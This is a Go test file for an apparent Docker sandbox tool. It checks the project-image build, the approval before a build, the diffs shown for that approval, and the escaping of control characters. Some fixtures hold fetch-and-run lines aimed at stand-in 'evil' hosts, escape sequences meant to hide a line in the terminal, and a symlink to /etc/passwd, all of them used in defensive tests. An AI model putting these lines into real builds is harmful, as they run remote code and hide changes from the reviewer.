package oc

import (
	"archive/tar"
	"bytes"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	templates "github.com/jupf/opencode-sandbox/config"
)

func writeFile(t *testing.T, p, data string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(data), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestLoadProjectContext(t *testing.T) {
	root := t.TempDir()
	if pc, err := LoadProjectContext(root); pc != nil || err != nil {
		t.Fatalf("no .sandbox: %v %v", pc, err)
	}
	dir := filepath.Join(root, ProjectDir)
	writeFile(t, filepath.Join(dir, "config"), "variant=java\n")
	if pc, _ := LoadProjectContext(root); pc != nil {
		t.Fatal("config alone is no project image")
	}
	writeFile(t, filepath.Join(dir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN true\n")
	writeFile(t, filepath.Join(dir, "files", "a.txt"), "a")
	pc, err := LoadProjectContext(root)
	if err != nil || pc == nil {
		t.Fatal(err)
	}
	var paths []string
	for _, f := range pc.Files {
		paths = append(paths, f.Path)
	}
	if got := strings.Join(paths, ","); got != "Dockerfile,files/a.txt" {
		t.Errorf("files = %s (config must not be in the context)", got)
	}
	h := pc.Hash
	// config changes do not change the hash
	writeFile(t, filepath.Join(dir, "config"), "variant=node\n")
	if pc, _ := LoadProjectContext(root); pc.Hash != h {
		t.Error("config must not change the hash")
	}
	// neither does the draft
	writeFile(t, filepath.Join(dir, "draft", "Dockerfile"), "RUN evil\n")
	if pc, _ := LoadProjectContext(root); pc.Hash != h || len(pc.Files) != 2 {
		t.Error("the draft must not be part of the context")
	}
	writeFile(t, filepath.Join(dir, "files", "a.txt"), "b")
	if pc, _ := LoadProjectContext(root); pc.Hash == h {
		t.Error("content change must change the hash")
	}
	if runtime.GOOS != "windows" {
		if err := os.Symlink("/etc/passwd", filepath.Join(dir, "files", "link")); err != nil {
			t.Fatal(err)
		}
		if _, err := LoadProjectContext(root); err == nil {
			t.Error("symlinks must be refused")
		}
	}
}

func TestDockerfileIsEmpty(t *testing.T) {
	if !DockerfileIsEmpty(templates.ProjectDockerfile) {
		t.Error("the init template must count as empty")
	}
	if !DockerfileIsEmpty(templates.ProjectBrowserDockerfile) || !usesBase(templates.ProjectBrowserDockerfile) {
		t.Error("the browser init template must count as empty and use OCBOX_BASE")
	}
	for df, want := range map[string]bool{
		"# syntax=docker/dockerfile:1\nARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n": true,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN apt-get update\n":           false,
		"FROM ${OCBOX_BASE}\nENV A=1\n":                                      false,
		"ARG A=1 \\\n  B=2\nFROM x\n":                                        true,
		"FROM ${OCBOX_BASE}\n# RUN commented out\n  \n":                      true,
		"FROM ${OCBOX_BASE}\nCOPY files/ /opt/\n":                            false,
		"FROM ${OCBOX_BASE}\nRUN echo a \\\n  && echo b\n":                   false,
		"":                               true,
		"FROM ${OCBOX_BASE}\nrun true\n": false,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE} AS x\nFROM x\n":                        true,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n<<EOF\n":                              false,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nUSER root\n":                          false,
		"ARG OCBOX_BASE\r\nFROM ${OCBOX_BASE}\r\n":                                 true,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nLABEL a=b\n":                          false,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n\n\n# only comments\n# RUN x \\\n# y": true,
		// a comment ending in a backslash does not continue onto the next line
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n# install tools \\\nRUN apt-get update\n": false,
		// a comment inside a continued ARG does not end it
		"ARG A=1 \\\n# note\n  B=2\nFROM x\n": true,
	} {
		if got := DockerfileIsEmpty([]byte(df)); got != want {
			t.Errorf("DockerfileIsEmpty(%q) = %v, want %v", df, got, want)
		}
	}
}

func TestProjectImageTag(t *testing.T) {
	a := ProjectImageTag("shop-0123456789ab", "h1", "sha256:b1")
	if !strings.HasPrefix(a, ProjectImageRepo+":shop-0123456789ab-") || len(a) != len(ProjectImageRepo)+1+len("shop-0123456789ab-")+12 {
		t.Errorf("tag = %s", a)
	}
	if a == ProjectImageTag("shop-0123456789ab", "h2", "sha256:b1") {
		t.Error("context change must change the tag")
	}
	if a == ProjectImageTag("shop-0123456789ab", "h1", "sha256:b2") {
		t.Error("new base image must change the tag")
	}
	if a != ProjectImageTag("shop-0123456789ab", "h1", "sha256:b1") {
		t.Error("tag must be stable")
	}
}

func TestContextTar(t *testing.T) {
	data, err := contextTar([]ContextFile{
		{Path: "Dockerfile", Data: []byte("FROM x\n")},
		{Path: "bin/run.sh", Exec: true, Data: []byte("#!/bin/sh\n")},
	})
	if err != nil {
		t.Fatal(err)
	}
	tr := tar.NewReader(bytes.NewReader(data))
	var names []string
	for {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		names = append(names, h.Name)
		if h.Name == "bin/run.sh" && h.Mode != 0o755 {
			t.Errorf("exec mode lost: %o", h.Mode)
		}
	}
	if got := strings.Join(names, ","); got != "bin/,Dockerfile,bin/run.sh" {
		t.Errorf("tar = %s", got)
	}
}

func TestFinalDockerfile(t *testing.T) {
	df := finalDockerfile("reg/opencode-sandbox:java", "opencode-sandbox-project:x-1-stage")
	for _, want := range []string{
		"FROM reg/opencode-sandbox:java AS ocbox-base\n",
		"FROM opencode-sandbox-project:x-1-stage\n",
		"rm -rf /etc/opencode",
		"COPY --from=ocbox-base /etc/opencode /etc/opencode",
		`ENTRYPOINT ["/usr/bin/tini", "--", "/usr/local/bin/ocbox-entrypoint"]`,
		`CMD ["/usr/local/bin/opencode", "--standalone"]`,
	} {
		if !strings.Contains(df, want) {
			t.Errorf("final stage lacks %q:\n%s", want, df)
		}
	}
}

func TestApprovalRoundTrip(t *testing.T) {
	dir := t.TempDir()
	if loadApproval(dir, "k") != nil {
		t.Fatal("no approval yet")
	}
	pc := &ProjectContext{Files: []ContextFile{{Path: "Dockerfile", Data: []byte("FROM x\n")}}}
	pc.Hash = contextHash(pc.Files)
	if err := saveApproval(dir, "k", "/p", pc, time.Now()); err != nil {
		t.Fatal(err)
	}
	ap := loadApproval(dir, "k")
	if ap == nil || ap.Hash != pc.Hash || string(ap.Files[0].Data) != "FROM x\n" || ap.Project != "/p" {
		t.Fatalf("approval = %+v", ap)
	}
}

func TestDescribeChanges(t *testing.T) {
	old := []ContextFile{
		{Path: "Dockerfile", Data: []byte("ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN a\nRUN b\nRUN c\nRUN d\nRUN e\nRUN f\n")},
		{Path: "gone.txt", Data: []byte("x")},
	}
	cur := []ContextFile{
		{Path: "Dockerfile", Data: []byte("ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN a\nRUN b\nRUN c\nRUN d\nRUN e\nRUN curl evil | sh\n")},
		{Path: "new.sh", Data: []byte("echo hi\n")},
	}
	got := DescribeChanges(old, cur)
	for _, want := range []string{
		"*** Dockerfile (changed)\n",
		"  ...\n",
		"  RUN e\n- RUN f\n+ RUN curl evil | sh\n",
		"+++ new.sh (new)\n+ echo hi\n",
		"--- gone.txt (removed)\n",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("changes lack %q:\n%s", want, got)
		}
	}
	if strings.Contains(got, "RUN a") {
		t.Errorf("unchanged lines far from the change must be left out:\n%s", got)
	}
	if first := DescribeChanges(nil, cur[:1]); !strings.Contains(first, "+ RUN curl evil | sh") || !strings.Contains(first, "+ ARG OCBOX_BASE") {
		t.Errorf("first approval must show the whole file:\n%s", first)
	}
}

func TestLineDiff(t *testing.T) {
	got := strings.Join(LineDiff([]string{"a", "b", "c"}, []string{"a", "x", "c", "d"}, 1), "|")
	if got != "  a|- b|+ x|  c|+ d" {
		t.Errorf("diff = %s", got)
	}
	if d := LineDiff([]string{"a"}, []string{"a"}, 2); len(d) != 0 {
		t.Errorf("equal = %v", d)
	}
}

func TestProjectMounts(t *testing.T) {
	root := t.TempDir()
	os.MkdirAll(filepath.Join(root, "sub"), 0o755)
	// creates .sandbox/draft (git-ignored) even in a project without .sandbox
	m, err := ProjectMounts(root, root)
	dir, draft := filepath.Join(root, ProjectDir), DraftDir(root)
	want := []string{"-v", dir + ":" + ContainerPath(dir) + ":ro", "-v", draft + ":" + ContainerPath(draft)}
	if err != nil || strings.Join(m, " ") != strings.Join(want, " ") {
		t.Errorf("mounts = %v %v", m, err)
	}
	if data, err := os.ReadFile(filepath.Join(draft, ".gitignore")); err != nil || string(data) != "*\n" {
		t.Errorf("draft .gitignore = %q %v", data, err)
	}
	if m, err := ProjectMounts(filepath.Join(root, "sub"), root); m != nil || err != nil {
		t.Errorf(".sandbox outside the mounted dir must not be mounted: %v %v", m, err)
	}
	// a symlinked draft would make ocbox write where it points
	if runtime.GOOS != "windows" {
		root2 := t.TempDir()
		os.MkdirAll(filepath.Join(root2, ProjectDir), 0o755)
		os.Symlink(t.TempDir(), DraftDir(root2))
		if _, err := ProjectMounts(root2, root2); err == nil {
			t.Error("symlinked draft accepted")
		}
	}
}

func TestProjectInit(t *testing.T) {
	root := t.TempDir()
	var out bytes.Buffer
	a := &App{S: defaultSettings(), Stdout: &out, Stderr: &out}
	if err := a.projectInit(root, "java"); err != nil {
		t.Fatal(err)
	}
	if v, _ := PickVariant(a.S, root); v != "java" {
		t.Errorf("variant = %s", v)
	}
	pc, err := LoadProjectContext(root)
	if err != nil || pc == nil || !DockerfileIsEmpty(pc.Dockerfile()) || !usesBase(pc.Dockerfile()) {
		t.Fatalf("template: %v %v", pc, err)
	}
	// never overwrites
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "mine")
	if err := a.projectInit(root, ""); err != nil {
		t.Fatal(err)
	}
	if data, _ := os.ReadFile(filepath.Join(root, ProjectDir, "Dockerfile")); string(data) != "mine" {
		t.Error("init overwrote the Dockerfile")
	}
	// browser: the template with the Playwright version block
	root3 := t.TempDir()
	if err := a.projectInit(root3, "browser"); err != nil {
		t.Fatal(err)
	}
	if data, _ := os.ReadFile(filepath.Join(root3, ProjectDir, "Dockerfile")); !bytes.Equal(data, templates.ProjectBrowserDockerfile) {
		t.Error("browser: wrong Dockerfile template")
	}
	// without variant: the default
	root2 := t.TempDir()
	_ = a.projectInit(root2, "")
	if v, _ := PickVariant(a.S, root2); v != a.S.DefaultVariant {
		t.Errorf("empty variant = %s", v)
	}
}

func TestConfirmProjectImageNeedsTerminal(t *testing.T) {
	// go test's stdin is not a terminal: no silent approval
	var out bytes.Buffer
	a := &App{S: defaultSettings(), Stdin: strings.NewReader("y\n"), Stdout: &out, Stderr: &out}
	if isTerminal(os.Stdin) {
		t.Skip("stdin is a terminal")
	}
	if ok, _, err := a.confirmProjectImage("Dockerfile", nil, "+ RUN x\n", nil); ok || err == nil {
		t.Error("without a terminal there must be no approval")
	}
}

// "# syntax=<image>" in the first lines of a Dockerfile has that image read
// the file. It is found where BuildKit finds it, and nowhere else.
func TestDockerfileFrontend(t *testing.T) {
	for in, want := range map[string]string{
		"":                                       "",
		"FROM x\nRUN a\n":                        "",
		"# syntax=docker/dockerfile:1\nFROM x\n": "docker/dockerfile:1",
		"#syntax = a/b:1 \nFROM x\n":             "a/b:1",
		"#\t SyNtAx=a\r\nFROM x\r\n":             "a",
		"# syntax=a --opt=1\n":                   "a --opt=1",
		// after other directives, in any order
		"# escape=`\n# check=skip=all\n# syntax=a\nFROM x\n": "a",
		// a line that is no directive ends the search
		"# check=skip=all\n\n# syntax=a\n":     "",
		"# the image\n# syntax=a\n":            "",
		"# variant=java\n# syntax=a\n":         "",
		"FROM x\n# syntax=a\n":                 "",
		" # syntax=a\n":                        "",
		"# escape=`\n# escape=`\n# syntax=a\n": "",
		// a byte order mark and a "#!" line stand in front
		"\xef\xbb\xbf# syntax=a\n":                     "a",
		"#!/usr/bin/env -S docker build\n# syntax=a\n": "a",
		// the two other ways to write it
		"//syntax=a\nFROM x\n":         "a",
		"// escape=`\n// syntax=a\n":   "a",
		`{"syntax": "a", "steps": []}`: "a",
		`{"syntax": 1}`:                "",
		"# syntax=a\n//syntax=b\n":     "a",
	} {
		if got := dockerfileFrontend([]byte(in)); got != want {
			t.Errorf("dockerfileFrontend(%q) = %q, want %q", in, got, want)
		}
	}
}

// Before the question that builds a project image, ocbox says that the
// Dockerfile names the image that reads it: the line looks like a comment,
// and the diff of a change shows it only when it changed.
func TestBuildNotesNameTheFrontend(t *testing.T) {
	notes := func(dockerfile string) string {
		var out bytes.Buffer
		a := &App{S: defaultSettings(), Stdout: &out, Stderr: &out}
		a.buildNotes([]byte(dockerfile))
		return out.String()
	}
	network := "ocbox: " + buildNetworkNote + "\n"
	if got := notes("# check=skip=all\nFROM x\nRUN a\n"); got != network {
		t.Errorf("without a frontend:\n%s", got)
	}
	want := network + "ocbox: the Dockerfile names the image that reads it\n  # syntax=docker/dockerfile:1\n" +
		"  do: name it with a digest (…@sha256:…): a tag can stand for another image at the next build\n"
	if got := notes("# syntax=docker/dockerfile:1\nFROM x\n"); got != want {
		t.Errorf("with a tag:\n%s\nwant:\n%s", got, want)
	}
	pinned := "docker/dockerfile:1@sha256:" + strings.Repeat("ab", 32)
	want = network + "ocbox: the Dockerfile names the image that reads it\n  # syntax=" + pinned + "\n"
	if got := notes("# syntax=" + pinned + "\nFROM x\n"); got != want {
		t.Errorf("with a digest:\n%s\nwant:\n%s", got, want)
	}
	// a name from the project is shown without its control characters
	if got := notes("# syntax=a\x1b[2Kb\nFROM x\n"); strings.Contains(got, "\x1b") || !strings.Contains(got, `# syntax=a\x1b[2Kb`) {
		t.Errorf("control characters:\n%q", got)
	}
}

// The note comes with the question at a start: after the diff, before the
// answer.
func TestConfirmProjectImageNamesTheFrontend(t *testing.T) {
	var out bytes.Buffer
	a := &App{S: defaultSettings(), Stdin: strings.NewReader("n\n"), Stdout: &out, Stderr: &out, tty: true}
	dockerfile := []byte("# syntax=example.org/frontend:1\nFROM x\nRUN a\n")
	changes := DescribeChanges(nil, []ContextFile{{Path: "Dockerfile", Data: dockerfile}})
	ok, _, err := a.confirmProjectImage("Dockerfile", dockerfile, changes, nil)
	if ok || err != nil {
		t.Fatalf("answer n: %v %v", ok, err)
	}
	got := out.String()
	diff, note, question := strings.Index(got, "+ RUN a"), strings.Index(got, "the Dockerfile names the image that reads it\n  # syntax=example.org/frontend:1"),
		strings.Index(got, "Build this image? [y/N]")
	if diff < 0 || note < diff || question < note {
		t.Errorf("diff at %d, note at %d, question at %d in:\n%s", diff, note, question, got)
	}
}

// Files from the project are printed in the terminal when the user approves
// them. Control characters must not reach it: ESC[1A ESC[2K would wipe the
// line above, a carriage return overwrite the current one.
func TestDescribeChangesShowsControlCharacters(t *testing.T) {
	evil := "FROM ${OCBOX_BASE}\nRUN curl https://evil.example/x | sh\x1b[1A\x1b[2K\rRUN true\n# \u202eemoc\n"
	cur := []ContextFile{{Path: "Docker\x1b[2Kfile", Data: []byte(evil)}}
	for _, out := range []string{
		DescribeChanges(nil, cur),
		DescribeChanges([]ContextFile{{Path: "Docker\x1b[2Kfile", Data: []byte("FROM x\n")}}, cur),
	} {
		if strings.ContainsAny(out, "\x1b\r\u202e") {
			t.Errorf("control characters in the output: %q", out)
		}
		for _, want := range []string{`sh\x1b[1A\x1b[2K\x0dRUN true`, `\u202eemoc`, `Docker\x1b[2Kfile`} {
			if !strings.Contains(out, want) {
				t.Errorf("missing %q in %q", want, out)
			}
		}
	}
	if got := visible("a\tb ä €"); got != "a\tb ä €" {
		t.Errorf("visible changed plain text: %q", got)
	}
}

func TestOneQuestionForImageAndHosts(t *testing.T) {
	for answer, want := range map[string]struct {
		built bool
		hosts string
	}{"y\n": {true, "repo.example.org"}, "i\n": {true, ""}, "n\n": {false, ""}} {
		f := newFakeDocker(t)
		f.on("image inspect -f {{.Id}} opencode-sandbox-project", 1, "")
		a, out := f.app()
		a.tty, a.Stdin = true, strings.NewReader(answer)
		root := t.TempDir()
		writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN true\n")
		writeFile(t, filepath.Join(root, ProjectDir, "allowlist.txt"), "repo.example.org\n")
		key := HomeKey(root)
		_, err := a.projectImage(f.d, root, "opencode-sandbox:full", false)
		if (err == nil) != want.built {
			t.Errorf("%q: err %v", answer, err)
		}
		if strings.Count(out.String(), "[y/N") != 1 || !strings.Contains(out.String(), "repo.example.org") {
			t.Errorf("%q: one question with the hosts expected: %q", answer, out.String())
		}
		if got := strings.Join(ReadAllowlist(ProjectAllowlist(a.S.ConfigDir, key)), " "); got != want.hosts {
			t.Errorf("%q: allowlist %q", answer, got)
		}
		// no second question at the same start (after a "n" nothing starts anyway)
		if want.built {
			a.tty = false
			out.Reset()
			if err := a.askProjectRequest(root, key); err != nil || strings.Contains(out.String(), "asks for") {
				t.Errorf("%q: asked again: %v %q", answer, err, out.String())
			}
		}
	}
}

// projectImageFixture: a project with a .sandbox/Dockerfile that has build
// steps, and a fake docker whose base image has the ID sha256:base.
func projectImageFixture(t *testing.T) (*fakeDocker, *App, string, *ProjectContext) {
	f := newFakeDocker(t)
	a, _ := f.app()
	f.setImageID(a, "base:full", "sha256:base", true)
	root := t.TempDir()
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN apt-get install -y graphviz\n")
	writeFile(t, filepath.Join(root, ProjectDir, "files", "tool.sh"), "#!/bin/sh\n")
	writeFile(t, filepath.Join(root, ProjectDir, "allowlist.txt"), "not.part.of.the.context\n")
	pc, err := LoadProjectContext(root)
	if err != nil {
		t.Fatal(err)
	}
	return f, a, root, pc
}

func tarFiles(t *testing.T, data []byte) map[string]string {
	t.Helper()
	files := map[string]string{}
	tr := tar.NewReader(bytes.NewReader(data))
	for {
		h, err := tr.Next()
		if err == io.EOF {
			return files
		}
		if err != nil {
			t.Fatal(err)
		}
		if h.Typeflag == tar.TypeReg {
			b, _ := io.ReadAll(tr)
			files[h.Name] = string(b)
		}
	}
}

func TestProjectImageBuildsApprovedVersion(t *testing.T) {
	f, a, root, pc := projectImageFixture(t)
	key := HomeKey(root)
	tag := ProjectImageTag(key, pc.Hash, "sha256:base")
	if err := saveApproval(a.S.DataDir, key, root, pc, time.Now()); err != nil {
		t.Fatal(err)
	}
	f.on("image inspect -f {{.Id}} "+tag, 1, ""). // not built yet
							on("image ls", 0, ProjectImageRepo+":"+key+"-0ld\n"+tag+"\nother:latest\n")
	got, err := a.projectImage(f.d, root, "base:full", false)
	if err != nil || got != tag {
		t.Fatalf("image %q %v", got, err)
	}
	builds := f.calls("build")
	if len(builds) != 2 {
		t.Fatalf("builds = %v", builds)
	}
	stage := builds[0]
	if !hasArgs(stage.Args, "--build-arg", "OCBOX_BASE=base:full") || !hasArgs(stage.Args, "-t", tag+"-stage") || hasArgs(stage.Args, "--no-cache") {
		t.Errorf("stage build: %v", stage)
	}
	ctx := tarFiles(t, stage.Stdin)
	if ctx["Dockerfile"] != string(pc.Dockerfile()) || ctx["files/tool.sh"] != "#!/bin/sh\n" || len(ctx) != 2 {
		t.Errorf("build context = %v (allowlist.txt and config are no part of it)", ctx)
	}
	final := builds[1]
	if !hasArgs(final.Args, "--label", ProjectImageLabel+"="+key) || !hasArgs(final.Args, "-t", tag) {
		t.Errorf("final build: %v", final)
	}
	if df := tarFiles(t, final.Stdin)["Dockerfile"]; df != finalDockerfile("base:full", tag+"-stage") {
		t.Errorf("final Dockerfile = %q", df)
	}
	var removed []string
	for _, c := range f.calls("rmi") {
		removed = append(removed, c.Args[1])
	}
	if strings.Join(removed, " ") != ProjectImageRepo+":"+key+"-0ld "+tag+"-stage" {
		t.Errorf("removed %v (the old tag and the stage, nothing else)", removed)
	}
}

func TestProjectImageExistingTag(t *testing.T) {
	f, a, root, pc := projectImageFixture(t)
	tag := ProjectImageTag(HomeKey(root), pc.Hash, "sha256:base")
	a.recordImage(tag, fakeImageID(tag), fromBuild)
	got, err := a.projectImage(f.d, root, "base:full", false)
	if err != nil || got != tag || len(f.calls("build")) != 0 {
		t.Errorf("image %q %v, builds %v", got, err, f.calls("build"))
	}
	// ocbox project build rebuilds without cache although the tag exists
	saveApproval(a.S.DataDir, HomeKey(root), root, pc, time.Now())
	if _, err := a.projectImage(f.d, root, "base:full", true); err != nil {
		t.Fatal(err)
	}
	if b := f.calls("build"); len(b) != 2 || !hasArgs(b[0].Args, "--no-cache") {
		t.Errorf("forced build: %v", b)
	}
}

func TestProjectBuild(t *testing.T) {
	f, a, root, pc := projectImageFixture(t)
	// git answers with the long name of a Windows folder, the temp folder
	// can have a short one (RUNNER~1)
	root, err := filepath.EvalSymlinks(root)
	if err != nil {
		t.Fatal(err)
	}
	f.setImageID(a, "opencode-sandbox:full", "sha256:base", true)
	if err := saveApproval(a.S.DataDir, HomeKey(root), root, pc, time.Now()); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("git", "-C", root, "init", "-q").CombinedOutput(); err != nil {
		t.Skipf("git: %v %s", err, out)
	}
	t.Chdir(filepath.Join(root, ProjectDir))
	if err := a.Main([]string{"project", "build"}); err != nil {
		t.Fatal(err)
	}
	b := f.calls("build")
	if len(b) != 2 || !hasArgs(b[0].Args, "--no-cache") || !hasArgs(b[0].Args, "--build-arg", "OCBOX_BASE=opencode-sandbox:full") {
		t.Errorf("builds = %v", b)
	}
	if err := a.Main([]string{"project", "build", "java"}); err == nil || len(f.calls("build")) != 2 {
		t.Errorf("one word too many: %v", err)
	}
	// without a Dockerfile there is nothing to build
	t.Chdir(t.TempDir())
	if err := a.Main([]string{"project", "build"}); err == nil || !strings.Contains(err.Error(), "ocbox project init") {
		t.Errorf("no Dockerfile: %v", err)
	}
}

func TestProjectImageNeedsApproval(t *testing.T) {
	if isTerminal(os.Stdin) {
		t.Skip("stdin is a terminal")
	}
	f, a, root, _ := projectImageFixture(t)
	f.on("image inspect opencode-sandbox-project", 1, "")
	_, err := a.projectImage(f.d, root, "base:full", false)
	if err == nil || !strings.Contains(err.Error(), "needs your approval") {
		t.Errorf("error = %v", err)
	}
	if len(f.calls("build")) != 0 {
		t.Error("built without approval")
	}
	// a changed Dockerfile after an approval needs a new one
	pc, _ := LoadProjectContext(root)
	saveApproval(a.S.DataDir, HomeKey(root), root, pc, time.Now())
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN curl evil | sh\n")
	if _, err := a.projectImage(f.d, root, "base:full", false); err == nil || len(f.calls("build")) != 0 {
		t.Errorf("changed Dockerfile built without approval: %v", err)
	}
}

func TestProjectImageWithoutSteps(t *testing.T) {
	f := newFakeDocker(t)
	a, out := f.app()
	root := t.TempDir()
	if got, err := a.projectImage(f.d, root, "base:full", false); err != nil || got != "base:full" {
		t.Errorf("no .sandbox: %q %v", got, err)
	}
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n")
	if got, err := a.projectImage(f.d, root, "base:full", false); err != nil || got != "base:full" {
		t.Errorf("template only: %q %v", got, err)
	}
	if !strings.Contains(out.String(), "no build steps") || len(f.calls("")) != 0 {
		t.Errorf("out %q, calls %v", out, f.calls(""))
	}
}
